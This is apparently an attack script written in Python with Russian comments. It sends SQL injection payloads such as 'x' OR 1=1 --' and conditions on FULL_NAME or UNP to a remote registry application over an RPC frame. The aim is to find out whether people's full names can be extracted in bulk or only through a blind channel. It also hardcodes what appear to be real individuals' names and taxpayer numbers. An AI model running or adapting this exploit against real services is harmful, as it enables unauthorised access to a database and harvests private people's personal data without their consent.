"""Эксперимент: как приложение строит карточку — что именно должно совпасть.

Вопрос решает, можно ли брать ФИО пачкой (открытым текстом из карточки) или
только посимвольно через слепой канал.  Прогоняем варианты, где совпадает то
ФИО, то УНП, то оба, и смотрим, появляется ли DTO `Data` с ФИО.

Запуск:
    python3 tools/grp/exp_card2.py
"""
import os
import re
import sys

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from rpc import build_frame, session_request  # noqa: E402

UNP = '100870774'
NAME = 'Готовко Ева Алексеевна'
NAME2 = 'Гукова Татьяна Эдуардовна'
UNP2 = '300541797'


def call(fio, unp, timeout=60):
    st, data, elapsed = session_request(build_frame(fio, unp), timeout=timeout)
    text = data.decode('utf-8', 'replace')
    msg = ''
    m = re.search(r'message="([^"]*)"', text)
    if m:
        msg = m.group(1)
    # DTO Data: ["by.sws.grp.shared.dto.Data/...", "", "104", "<ФИО>", "<УНП>"]
    names = re.findall(r'"([А-ЯЁ][а-яё]+(?: [А-ЯЁ][а-яё]+)+)","(\d{9})"', text)
    return st, len(data), elapsed, names, msg, text


def show(label, fio, unp):
    st, n, elapsed, names, msg, text = call(fio, unp)
    print('  %-52s %4d B %.2fs карточек=%d %s'
          % (label, n, elapsed, len(names), names if names else (msg[:60] if msg else '')))
    if names:
        print('      %s' % text[:500])
    return text


def main():
    print('== контроль ==')
    show('ФИО точно + УНП точно', NAME, UNP)

    print()
    print('== что открывает карточку: ФИО, УНП или оба ==')
    show('инъекция 1=1 + ФИО точно', NAME, "x' OR 1=1 --")
    show('инъекция по UNP + ФИО точно', NAME, "x' OR (UNP='%s') --" % UNP)
    show('инъекция по FULL_NAME + ФИО точно', NAME,
         "x' OR (FULL_NAME='%s') --" % NAME)
    show('инъекция по FULL_NAME + ФИО ЧУЖОЕ (пустышка)', 'Тест Тест Тест',
         "x' OR (FULL_NAME='%s') --" % NAME)
    show('инъекция по UNP + ФИО ЧУЖОЕ (пустышка)', 'Тест Тест Тест',
         "x' OR (UNP='%s') --" % UNP)
    show('ФИО точно + УНП пустой', NAME, '')
    show('ФИО точно + УНП с хвостом (не совпадёт как строка)', NAME,
         "%s' AND '1'='1" % UNP)
    show('ФИО точно + УНП другой, инъекция 1=1', NAME2, "x' OR 1=1 --")

    print()
    print('== сколько строк отдаёт карточка при инъекции ==')
    for label, unp in (("инъекция 1=1", "x' OR 1=1 --"),
                       ("инъекция по UNP", "x' OR (UNP='%s') --" % UNP)):
        st, n, elapsed, names, msg, text = call(NAME, unp)
        print('  %-20s байт=%d карточек=%d %s' % (label, n, len(names), names))


if __name__ == '__main__':
    main()
